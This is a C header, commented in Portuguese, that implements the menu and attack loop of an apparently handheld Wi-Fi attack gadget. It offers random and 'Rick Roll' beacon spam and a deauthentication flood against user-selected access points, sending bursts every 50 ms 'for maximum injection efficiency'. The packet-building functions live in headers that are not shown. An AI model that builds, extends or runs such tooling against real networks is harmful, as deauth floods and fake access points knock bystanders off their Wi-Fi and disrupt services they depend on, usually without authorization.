#pragma once
#include "config.h"
#include "ui.h"
#include "overflow_attack_wifi.h"
#include "wifi_tools.h"

// ══════════════════════════════════════════════════════════
//  telas_hack.h — UI for Offensive Security (Phase 1)
// ══════════════════════════════════════════════════════════

static int hackSel = 0;
static const int HACK_OPTIONS_COUNT = 4;
static const char* hackOptions[] = {
  "1. BEACON SPAM (RANDOM)",
  "2. RICK ROLL BEACON",
  "3. DEAUTH (Alvos Sel.)",
  "4. PARAR ATAQUE"
};

static void telaWifiHackMenu() {
  tft.fillScreen(COR_FUNDO);
  ui_drawHeader("OFFENSIVE");
  ui_drawFooter("BTN1:NAV", "BTN2:ATACAR");

  int startY = CONTENT_Y + 10;
  int lineH = 22;

  // Mostra o ataque atual se houver
  tft.setTextSize(1);
  if (currentAttack != ATTACK_NONE) {
    tft.setTextColor(COR_NEON_GREEN);
    tft.setCursor(4, startY);
    tft.print("STATUS: ATACANDO!");
  } else {
    tft.setTextColor(COR_CINZA);
    tft.setCursor(4, startY);
    tft.print("STATUS: INATIVO");
  }
  startY += 16;

  for (int i = 0; i < HACK_OPTIONS_COUNT; i++) {
    int y = startY + (i * lineH);
    bool sel = (i == hackSel);

    if (sel) {
      tft.fillRect(0, y, LARGURA, lineH, COR_DANGER);
    }
    tft.setTextColor(sel ? COR_BRANCO : COR_DANGER);
    tft.setTextSize(1);
    tft.setCursor(10, y + 6);
    tft.print(hackOptions[i]);
  }
}

static void wifiHackScrollNext() {
  hackSel = (hackSel + 1) % HACK_OPTIONS_COUNT;
  telaWifiHackMenu();
}

static void wifiHackExecute() {
  if (hackSel == 3) {
    // PARAR ATAQUE
    startWiFiAttack(ATTACK_NONE);
    telaWifiHackMenu();
    return;
  }

  if (hackSel == 0) startWiFiAttack(ATTACK_BEACON_RANDOM);
  if (hackSel == 1) startWiFiAttack(ATTACK_BEACON_RICKROLL);
  if (hackSel == 2) {
    // Verifica se tem algo selecionado
    bool hasTarget = false;
    for(int i=0; i<wifiCount; i++) {
      if(wifiList[i].selected) hasTarget = true;
    }
    if(!hasTarget) {
      // Nenhum selecionado
      tft.fillRect(0, CONTENT_Y, LARGURA, CONTENT_H, COR_FUNDO);
      tft.setTextColor(COR_DANGER);
      tft.setCursor(10, CONTENT_Y + 20);
      tft.print("ERRO: NENHUM ALVO!");
      tft.setCursor(10, CONTENT_Y + 35);
      tft.print("Selecione no WIFI SCAN");
      delay(2000);
      telaWifiHackMenu();
      return;
    }
    startWiFiAttack(ATTACK_DEAUTH_FLOOD);
  }
  
  // Desenha tela de ataque rodando
  tft.fillScreen(COR_DANGER);
  tft.fillRect(4, 4, LARGURA-8, ALTURA-8, COR_FUNDO);
  
  tft.setTextColor(COR_DANGER);
  tft.setTextSize(2);
  tft.setCursor(LARGURA/2 - 40, CONTENT_Y);
  tft.print("ATACANDO");
  
  tft.setTextSize(1);
  tft.setTextColor(COR_BRANCO);
  tft.setCursor(10, ALTURA - 20);
  tft.print("BTN2 PARA PARAR");
}

static unsigned long lastPacketScreenUpdate = 0;

static void wifiHackLoop() {
  if (currentAttack == ATTACK_NONE) return;

  unsigned long now = millis();
  
  // Rajadas a cada 50ms para máxima eficiência na injeção
  if (now - lastAttackTime > 50) {
    lastAttackTime = now;

    if (currentAttack == ATTACK_BEACON_RICKROLL || currentAttack == ATTACK_BEACON_RANDOM) {
      // Dispara todos os Fake APs na mesma rajada
      for (int i = 0; i < fakeAPCount; i++) {
        sendBeacon(fakeAPs[i]);
        attackCount++;
      }
    } 
    else if (currentAttack == ATTACK_DEAUTH_FLOOD) {
      // Inunda os APs selecionados com pacotes de Deauth (Broadcast)
      for(int i = 0; i < wifiCount; i++) {
        if(wifiList[i].selected) {
          // sendDeauth espera: (apMac, canal, reasonCode)
          sendDeauth(wifiList[i].bssid, wifiList[i].channel, 7);
          attackCount += 5; // A função envia 5 pacotes por vez
        }
      }
    }
  }

  // Atualizar contador na tela a cada 200ms
  if (now - lastPacketScreenUpdate > 200) {
    lastPacketScreenUpdate = now;
    tft.fillRect(10, CONTENT_Y + 30, LARGURA - 20, 20, COR_FUNDO);
    tft.setTextColor(COR_NEON_YELLOW);
    tft.setTextSize(1);
    tft.setCursor(LARGURA/2 - 30, CONTENT_Y + 35);
    tft.print("Pkts: ");
    tft.print(attackCount);
  }
}
